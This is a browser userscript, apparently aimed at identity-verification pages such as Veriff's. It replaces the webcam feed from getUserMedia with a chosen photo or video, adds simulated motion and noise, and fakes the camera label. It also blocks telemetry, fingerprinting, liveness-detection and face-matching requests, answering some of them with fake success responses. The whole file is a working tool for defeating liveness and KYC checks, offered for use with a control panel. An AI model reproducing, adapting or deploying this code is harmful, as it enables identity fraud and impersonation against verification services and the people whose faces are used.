(function(){
'use strict';
if (window._JAPA_SISTEMA) return;
window._JAPA_SISTEMA = true;

var CONFIG = {
  resolucao: { largura: 720, altura: 1280 },
  espelhar: true,
  ruido: 'leve',            // 'leve' | 'denso' | 'off'
  aplicarTransformNoVideo: false,
  titulo: 'brycelarkin',
  link: 'https://brycelarkin.xyz',
  scriptsBloqueados: ['device-id.js','sentry.io/','/sdk','veriff.com/r/'],
  endpointsFetch: ['/api/v2/events','/api/v2/telemetry','/api/v2/metrics','/api/v2/logs','/api/v2/device-fingerprint','/api/v2/liveness-detection','/api/v2/face-detection','/api/v2/face-matching'],
  excecoesFetch: ['/images'],
  excecaoXhr: '/images',
  trocaClasses: [{old:'s5wu48f',nw:'SCRIPT'},{old:'transform',nw:'block'}],
  paleta: { fundo:'rgba(17,24,32,.94)', borda:'rgba(0,229,255,.25)', texto:'#e8edf2', acento:'#00e5ff', ok:'linear-gradient(135deg,#00ff88,#00b060)', erro:'#ff4466' }
};

var cv = document.createElement('canvas');
cv.width = CONFIG.resolucao.largura; cv.height = CONFIG.resolucao.altura;
var cx = cv.getContext('2d', { alpha:false, desynchronized:true });

var v = document.createElement('video');
v.muted = true; v.loop = true; v.playsInline = true;
v.setAttribute('webkit-playsinline','true');

var media = null, isV = false, raf = 0, pc = null, streamAtual = null;

var st = { z:1.10, x:0, y:0, t:0, live:true, tremor:0.02, natural:true, ruido:CONFIG.ruido==='denso'?18:CONFIG.ruido==='leve'?5:0 };

/* ---------- interceptores ---------- */
function instalarInterceptores(){
  if (window._JAPA_NET) return; window._JAPA_NET = true;

  var origCreate = document.createElement.bind(document);
  document.createElement = function(tag){
    var el = origCreate(tag);
    if (String(tag).toLowerCase() === 'script'){
      Object.defineProperty(el,'src',{
        set:function(url){
          if (url && CONFIG.scriptsBloqueados.some(function(b){return url.indexOf(b)>-1;})){ console.log('[BL] script bloqueado', url); return; }
          el.setAttribute('src', url);
        }
      });
    }
    return el;
  };

  new MutationObserver(function(list){
    list.forEach(function(m){ m.addedNodes.forEach(function(n){
      if (n.tagName==='SCRIPT' && n.src && CONFIG.scriptsBloqueados.some(function(b){return n.src.indexOf(b)>-1;})) n.remove();
    });});
  }).observe(document.documentElement,{childList:true,subtree:true});

  var origFetch = window.fetch;
  window.fetch = function(){
    var args = arguments, url = args[0] ? String(args[0]) : '';
    if (url){
      if (CONFIG.excecoesFetch.some(function(t){return url.indexOf(t)>-1;})) return origFetch.apply(window,args);
      if (CONFIG.endpointsFetch.some(function(e){return url.indexOf(e)>-1;})){
        console.log('[BL] fetch bloqueado', url);
        var stub = { ok:true, status:200, json:function(){return Promise.resolve({});}, text:function(){return Promise.resolve('');} };
        stub.clone = function(){ return stub; };
        return Promise.resolve(stub);
      }
    }
    return origFetch.apply(window,args);
  };

  var origOpen = XMLHttpRequest.prototype.open, origSend = XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.open = function(m,u){
    this._bl = String(u).indexOf('/api/v2/')>-1 && String(u).indexOf(CONFIG.excecaoXhr)===-1;
    return origOpen.apply(this,arguments);
  };
  XMLHttpRequest.prototype.send = function(){
    if (this._bl){ console.log('[BL] XHR bloqueado', this.responseURL||''); return; }
    return origSend.apply(this,arguments);
  };

  var j = CONFIG.trocaClasses;
  var troca = function(el){
    if (el.nodeType!==1) return;
    j.forEach(function(p){
      if (p.old.split(' ').some(function(c){return el.classList.contains(c);})){
        el.classList.remove.apply(el.classList,p.old.split(' '));
        el.classList.add.apply(el.classList,p.nw.split(' '));
      }
    });
  };
  new MutationObserver(function(list){
    list.forEach(function(m){ m.addedNodes.forEach(function(n){
      troca(n);
      if (n.querySelectorAll) j.forEach(function(p){ n.querySelectorAll('.'+p.old.replace(/\s/g,'.')).forEach(troca); });
    });});
  }).observe(document.body || document.documentElement,{childList:true,subtree:true});
}

/* ---------- hook getUserMedia ---------- */
function hook(){
  if (!navigator.mediaDevices || navigator.mediaDevices._h) return;
  navigator.mediaDevices._h = true;
  var gUM = navigator.mediaDevices.getUserMedia.bind(navigator.mediaDevices);

  navigator.mediaDevices.getUserMedia = function(c){
    if (c && c.video){
      montarPainel();
      iniciarLoop();
      streamAtual = cv.captureStream(30);
      var track = streamAtual.getVideoTracks()[0];
      var gs = track.getSettings.bind(track);
      track.getSettings = function(){
        return Object.assign({}, gs(), { width:cv.width, height:cv.height, frameRate:30, facingMode:'user' });
      };
      Object.defineProperty(track,'label',{get:function(){return 'Camera Frontal Nativa';}});
      return Promise.resolve(streamAtual);
    }
    return gUM(c);
  };
}

/* ---------- render ---------- */
function iniciarLoop(){
  if (raf) return;
  (function loop(){
    cx.fillStyle = '#0c0a0f';
    cx.fillRect(0,0,cv.width,cv.height);

    if (media){
      if (st.live) st.t += st.tremor;
      var mw = isV ? v.videoWidth : media.width;
      var mh = isV ? v.videoHeight : media.height;
      if (mw>0){
        var s = Math.max(cv.width/mw, cv.height/mh) * st.z;
        var tx = st.live ? (Math.sin(st.t*1.7)*2.5 + Math.cos(st.t*3.1)*1.2) : 0;
        var ty = st.live ? (Math.cos(st.t*1.2)*3.0 + Math.sin(st.t*2.5)*1.5) : 0;

        cx.save();
        if (CONFIG.espelhar){ cx.translate(cv.width,0); cx.scale(-1,1); }
        cx.filter = st.natural ? 'contrast(1.08) saturate(1.04) brightness(1.01)' : 'none';
        cx.drawImage(media,(cv.width-mw*s)/2+st.x+tx,(cv.height-mh*s)/2+st.y+ty,mw*s,mh*s);
        cx.restore();

        if (st.ruido>0 && st.live){
          if (CONFIG.ruido==='denso'){
            var d = cx.getImageData(0,0,cv.width,cv.height), p = d.data;
            for (var i=0;i<p.length;i+=4){ var n=(Math.random()-.5)*st.ruido; p[i]+=n; p[i+1]+=n; p[i+2]+=n; }
            cx.putImageData(d,0,0);
          } else {
            cx.fillStyle = 'rgba(255,255,255,'+(Math.random()*0.015)+')';
            cx.fillRect(0,0,cv.width,cv.height);
          }
        }
      }
    }
    raf = requestAnimationFrame(loop);
  })();
}

/* ---------- UI ---------- */
function botao(estilos){
  var b = document.createElement('button');
  b.type = 'button';
  Object.assign(b.style,{boxSizing:'border-box',fontFamily:"'DM Sans',sans-serif",cursor:'pointer',transition:'transform .14s ease, filter .16s ease'},estilos);
  b.addEventListener('pointerenter',function(){b.style.filter='brightness(1.08)';});
  b.addEventListener('pointerleave',function(){b.style.filter='';b.style.transform='';});
  b.addEventListener('pointerdown',function(){b.style.transform='scale(.97)';});
  b.addEventListener('pointerup',function(){b.style.transform='';});
  return b;
}

function montarPainel(){
  if (document.getElementById('bl-painel')) return;
  var c = CONFIG.paleta;

  var F = document.createElement('div');
  F.id = 'bl-painel';
  Object.assign(F.style,{boxSizing:'border-box',position:'fixed',top:'10px',right:'10px',width:'164px',padding:'8px',
    background:c.fundo,border:'1px solid '+c.borda,borderRadius:'14px',color:c.texto,zIndex:'2147483647',
    fontSize:'12px',fontFamily:"'DM Sans',sans-serif",lineHeight:'1.3',boxShadow:'0 14px 32px rgba(0,0,0,.45)',
    backdropFilter:'blur(8px)',userSelect:'none',touchAction:'none',willChange:'transform'});
  document.body.appendChild(F);

  var barra = document.createElement('div');
  Object.assign(barra.style,{display:'flex',alignItems:'center',justifyContent:'space-between',gap:'4px',width:'100%',
    background:'rgba(0,229,255,.08)',border:'1px solid rgba(0,229,255,.2)',borderRadius:'9px',padding:'5px 7px',marginBottom:'6px',cursor:'move'});
  F.appendChild(barra);

  var marca = document.createElement('a');
  marca.href = CONFIG.link; marca.target = '_blank'; marca.rel = 'noopener noreferrer';
  marca.innerText = CONFIG.titulo;
  Object.assign(marca.style,{color:c.acento,fontWeight:'800',fontSize:'10px',textDecoration:'none',overflow:'hidden',textOverflow:'ellipsis',whiteSpace:'nowrap'});
  marca.addEventListener('click',function(e){e.stopPropagation();});
  barra.appendChild(marca);

  var min = botao({flexShrink:'0',border:'none',background:'transparent',color:c.acento,fontWeight:'800',fontSize:'11px',lineHeight:'1',padding:'0 2px'});
  min.innerText = '▾';
  barra.appendChild(min);

  var conteudo = document.createElement('div');
  F.appendChild(conteudo);

  var minizado = false;
  function alternar(){
    minizado = !minizado;
    conteudo.style.display = minizado ? 'none' : 'block';
    marca.style.display = minizado ? 'none' : 'inline';
    min.innerText = minizado ? '▸' : '▾';
    barra.style.justifyContent = minizado ? 'center' : 'space-between';
    barra.style.marginBottom = minizado ? '0' : '6px';
    F.style.width = minizado ? '44px' : '164px';
  }
  barra.onclick = alternar;
  min.onclick = function(e){e.stopPropagation();alternar();};

  /* rascunho: arrastar */
  var arrastando = false, ox=0, oy=0;
  function pega(e){
    if (['BUTTON','INPUT','LABEL','A'].indexOf(e.target.tagName)>-1) return;
    var p = e.touches ? e.touches[0] : e;
    arrastando = true; ox = p.clientX - F.offsetLeft; oy = p.clientY - F.offsetTop;
  }
  function move(e){
    if (!arrastando) return; e.preventDefault();
    var p = e.touches ? e.touches[0] : e;
    F.style.left = (p.clientX-ox)+'px'; F.style.top = (p.clientY-oy)+'px'; F.style.right = 'auto';
  }
  function solta(){ arrastando = false; }
  F.addEventListener('mousedown',pega); document.addEventListener('mousemove',move,{passive:false}); document.addEventListener('mouseup',solta);
  F.addEventListener('touchstart',pega,{passive:false}); document.addEventListener('touchmove',move,{passive:false}); document.addEventListener('touchend',solta);

  /* selecionar */
  var btnVideo = botao({width:'100%',marginTop:'2px',padding:'9px 10px',borderRadius:'10px',border:'none',background:c.ok,color:'#04121a',fontWeight:'800',fontSize:'11px'});
  btnVideo.innerText = 'Selecionar Video';
  conteudo.appendChild(btnVideo);

  var btnFoto = botao({width:'100%',marginTop:'6px',padding:'9px 10px',borderRadius:'10px',border:'none',background:c.ok,color:'#04121a',fontWeight:'800',fontSize:'11px'});
  btnFoto.innerText = 'Selecionar Foto';
  conteudo.appendChild(btnFoto);

  var btnDel = botao({width:'100%',marginTop:'6px',padding:'7px 8px',display:'none',borderRadius:'10px',border:'1px solid rgba(255,68,102,.35)',background:'rgba(255,68,102,.14)',color:c.erro,fontWeight:'700',fontSize:'11px'});
  btnDel.innerText = 'Excluir';
  conteudo.appendChild(btnDel);

  function marcarPronto(tipo){
    btnDel.style.display = 'block';
    if (tipo === 'video') { btnVideo.innerText = 'Video Pronto'; btnFoto.innerText = 'Selecionar Foto'; }
    else { btnFoto.innerText = 'Foto Pronta'; btnVideo.innerText = 'Selecionar Video'; }
  }

  btnVideo.onclick = function(){
    var inp = document.createElement('input');
    inp.type = 'file'; inp.accept = 'video/*';
    inp.onchange = function(e){
      var f = e.target.files[0]; if(!f) return;
      var url = URL.createObjectURL(f);
      isV = true;
      v.src = url;
      v.muted = true; v.loop = true; v.playsInline = true;
      v.onloadeddata = function(){
        v.play().catch(function(){});
        media = v;
        marcarPronto('video');
      };
    };
    inp.click();
  };

  btnFoto.onclick = function(){
    var inp = document.createElement('input');
    inp.type = 'file'; inp.accept = 'image/*';
    inp.onchange = function(e){
      var f = e.target.files[0]; if(!f) return;
      var url = URL.createObjectURL(f);
      isV = false;
      var img = new Image();
      img.onload = function(){
        media = img;
        marcarPronto('foto');
      };
      img.onerror = function(){ alert('Erro ao carregar a foto.'); };
      img.src = url;
    };
    inp.click();
  };

  btnDel.onclick = function(){
    media = null; isV = false; v.pause(); v.removeAttribute('src'); v.load();
    btnFoto.innerText = 'Selecionar Foto';
    btnVideo.innerText = 'Selecionar Video';
    btnDel.style.display = 'none';
  };

  /* joystick */
  var joyWrap = document.createElement('div');
  Object.assign(joyWrap.style,{marginTop:'8px',padding:'6px',borderRadius:'10px',background:'#161e28',border:'1px solid rgba(0,229,255,.16)',display:'flex',flexDirection:'column',alignItems:'center',gap:'4px'});
  var joyTop = document.createElement('div');
  Object.assign(joyTop.style,{width:'100%',display:'flex',justifyContent:'space-between',fontSize:'10px',color:'#b8c4cf',fontWeight:'700'});
  joyTop.innerHTML = '<span>❖ Joystick</span><span id="bl-coord" style="color:#00e5ff;font-variant-numeric:tabular-nums">0, 0</span>';
  joyWrap.appendChild(joyTop);

  var pad = document.createElement('div');
  Object.assign(pad.style,{position:'relative',width:'84px',height:'84px',borderRadius:'50%',background:'radial-gradient(circle at center, rgba(0,229,255,.12) 0%, #111820 75%)',border:'1px solid rgba(0,229,255,.3)',touchAction:'none',cursor:'grab'});
  var knob = document.createElement('div');
  Object.assign(knob.style,{position:'absolute',left:'50%',top:'50%',width:'28px',height:'28px',marginLeft:'-14px',marginTop:'-14px',borderRadius:'50%',background:'linear-gradient(135deg,#00e5ff,#0099cc)',border:'2px solid #e8edf2',boxShadow:'0 4px 12px rgba(0,229,255,.35)',pointerEvents:'none',transition:'transform .12s ease'});
  pad.appendChild(knob); joyWrap.appendChild(pad); conteudo.appendChild(joyWrap);

  var puxando = false; var R = 26;
  function coord(){ return document.getElementById('bl-coord'); }
  function sinc(dx,dy){
    knob.style.transform = 'translate('+dx+'px,'+dy+'px)';
    var escala = Math.max(1,st.z), max = 60/escala;
    st.x = Math.max(-120,Math.min(120,Math.round((dx/R)*max)));
    st.y = Math.max(-120,Math.min(120,Math.round((dy/R)*max)));
    coord().innerText = st.x+', '+st.y;
  }
  function doPonteiro(x,y){
    var r = pad.getBoundingClientRect(), dx = x-(r.left+r.width/2), dy = y-(r.top+r.height/2), d = Math.hypot(dx,dy);
    if (d>R){ dx = dx/d*R; dy = dy/d*R; }
    sinc(dx,dy);
  }
  pad.addEventListener('pointerdown',function(e){puxando=true;pad.setPointerCapture(e.pointerId);pad.style.cursor='grabbing';knob.style.transition='none';doPonteiro(e.clientX,e.clientY);});
  pad.addEventListener('pointermove',function(e){if(puxando)doPonteiro(e.clientX,e.clientY);});
  function soltarJoy(){ if(!puxando)return; puxando=false; pad.style.cursor='grab'; knob.style.transition='transform .16s ease'; sinc(0,0); }
  pad.addEventListener('pointerup',soltarJoy); pad.addEventListener('pointercancel',soltarJoy);
  pad.addEventListener('dblclick',function(){knob.style.transition='transform .16s ease';sinc(0,0);});

  /* movimentação viva */
  var live = document.createElement('div');
  Object.assign(live.style,{marginTop:'8px',padding:'5px 8px',borderRadius:'9px',background:'#161e28',border:'1px solid rgba(0,229,255,.12)',display:'flex',alignItems:'center',justifyContent:'space-between'});
  live.innerHTML = '<span style="font-size:11px;font-weight:600;color:#c9d3dc">◎ Mov. Viva</span>';
  var chk = document.createElement('input');
  chk.type = 'checkbox'; chk.checked = st.live;
  Object.assign(chk.style,{width:'15px',height:'15px',margin:'0',cursor:'pointer',accentColor:'#00e5ff'});
  chk.onchange = function(){ st.live = chk.checked; };
  live.appendChild(chk); conteudo.appendChild(live);

  /* passo */
  function passo(icone,rotulo,min,max,def,on){
    var wrap = document.createElement('div');
    Object.assign(wrap.style,{marginTop:'7px',padding:'6px 7px',borderRadius:'9px',background:'#161e28',border:'1px solid rgba(0,229,255,.12)'});
    var top = document.createElement('div');
    Object.assign(top.style,{display:'flex',justifyContent:'space-between',alignItems:'center',marginBottom:'5px',fontSize:'10px',fontWeight:'700',color:'#b8c4cf'});
    top.innerHTML = '<span>'+icone+' '+rotulo+'</span><span style="color:#00e5ff" id="bl-'+rotulo+'">'+def+'</span>';
    wrap.appendChild(top);
    var row = document.createElement('div');
    Object.assign(row.style,{display:'grid',gridTemplateColumns:'1fr 1fr',gap:'4px'});
    var cur = def;
    function set(n){ cur = Math.min(max,Math.max(min,Math.round(n*100)/100)); document.getElementById('bl-'+rotulo).innerText = cur; on(cur); }
    var m = botao({minHeight:'28px',padding:'4px 0',background:'#111820',color:'#e8edf2',border:'1px solid rgba(0,229,255,.22)',borderRadius:'8px',fontSize:'14px',fontWeight:'800'});
    m.innerText = '−'; m.onclick = function(){set(cur-0.05);};
    var p = botao({minHeight:'28px',padding:'4px 0',background:'rgba(0,229,255,.14)',color:'#00e5ff',border:'1px solid rgba(0,229,255,.35)',borderRadius:'8px',fontSize:'14px',fontWeight:'800'});
    p.innerText = '+'; p.onclick = function(){set(cur+0.05);};
    row.appendChild(m); row.appendChild(p); wrap.appendChild(row);
    return wrap;
  }
  conteudo.appendChild(passo('🔍','Zoom',1,2,st.z,function(v){st.z=v;}));
  conteudo.appendChild(passo('✦','Ruido',0,40,st.ruido,function(v){st.ruido=v;}));

  btnFoto.onclick = function(){
    var inp = document.createElement('input');
    inp.type = 'file'; inp.accept = 'image/*,video/*';
    inp.onchange = function(e){
      var f = e.target.files[0]; if(!f) return;
      var url = URL.createObjectURL(f);
      if (f.type.indexOf('video/')===0){
        isV = true; v.src = url;
        v.play().catch(function(){});
        media = v;
      } else {
        isV = false;
        var img = new Image();
        img.onload = function(){ media = img; };
        img.src = url;
      }
      btnFoto.innerText = '✓ Media Pronta';
      btnDel.style.display = 'block';
    };
    inp.click();
  };

  btnDel.onclick = function(){
    media = null; isV = false; v.pause(); v.removeAttribute('src');
    btnFoto.innerText = '⊕ Selecionar Foto';
    btnDel.style.display = 'none';
  };
}

/* ---------- boot ---------- */
function boot(){
  hook();
  if (document.body) montarPainel();
  else document.addEventListener('DOMContentLoaded',function(){ instalarInterceptores(); montarPainel(); },{once:true});
  if (document.documentElement) instalarInterceptores();
}

boot();
setInterval(hook, 1000);
})();
